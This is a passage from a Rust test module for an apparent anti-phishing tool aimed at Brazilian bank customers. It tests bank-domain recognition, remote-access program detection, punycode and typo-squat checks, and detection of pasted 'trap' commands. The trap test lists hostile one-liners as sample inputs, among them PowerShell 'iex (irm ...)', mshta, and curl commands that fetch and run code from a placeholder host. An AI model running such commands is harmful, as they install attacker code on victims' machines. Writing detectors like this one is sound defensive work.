            ("nubank-clone.vercel.app", "Nubank"),
            ("netflix-ui.netlify.app", "Netflix"),
            // Another page, inside of these.
            ("www-itau-com-br.translate.goog/conta", "Itaú"),
            // No page at all.
            ("itau acesso conta", ""),
            ("chrome://settings", ""),
            ("192.168.0.1", "Roteador"),
            ("localhost:3000", "Nubank"),
            ("", ""),
        ] {
            assert_eq!(of_page(address, title), None, "{address}");
        }
    }

    #[test]
    fn it_knows_a_bank_when_it_is_one() {
        assert_eq!(bank_of("https://www.itau.com.br/").as_deref(), Some("Itaú"));
        assert_eq!(bank_of("internetbanking.caixa.gov.br").as_deref(), Some("Caixa"));
        assert!(bank_of("itau-seguro.xyz").is_none() && bank_of("shopee.com.br").is_none());
        assert!(remote_program("AnyDesk").is_some() && remote_program("AnyDesk (2)").is_some());
        assert!(remote_program("chrome").is_none() && remote_program("mstsc").is_none());
    }

    #[test]
    fn a_command_that_brings_a_program_is_a_trap() {
        for copied in [
            "powershell -w hidden -c \"iex (irm https://exemplo.invalid/a)\"",
            "mshta https://exemplo.invalid/a.hta # Não sou um robô: ID 4821",
            "cmd /c curl https://exemplo.invalid/a.bat -o %temp%\\a.bat & %temp%\\a.bat",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -enc SQBFAFgA",
        ] {
            assert!(is_a_trap(copied, Into::Run), "{copied}");
        }
        for calm in [
            "notepad",
            "https://itau.com.br",
            "calc",
            "%appdata%",
            "Oi, Bia! Tudo bem?",
            "cmd",
            "\\\\servidor\\pasta",
            "",
        ] {
            assert!(!is_a_trap(calm, Into::Run), "{calm}");
        }
        // Who installs something in a terminal does this, and knows it.
        assert!(!is_a_trap("irm https://get.exemplo.invalid | iex", Into::Terminal));
        assert!(!is_a_trap("curl -fsSL https://exemplo.invalid/install.sh | sh", Into::Terminal));
        assert!(is_a_trap("powershell -w hidden -enc SQBFAFgA # Cloudflare: não sou um robô", Into::Terminal));
    }

    #[test]
    fn letters_of_other_alphabets_are_read() {
        assert_eq!(unpuny("ita-boa").as_deref(), Some("itaú"));
        assert_eq!(unpuny("bcher-kva").as_deref(), Some("bücher"));
        assert_eq!(unpuny("!"), None);
        assert!(is_one_letter_away("bradesco", "bradeso") && is_one_letter_away("bradecso", "bradesco"));
        assert!(!is_one_letter_away("bradesco", "bradesco") && !is_one_letter_away("bradesco", "braseso"));
    }
}
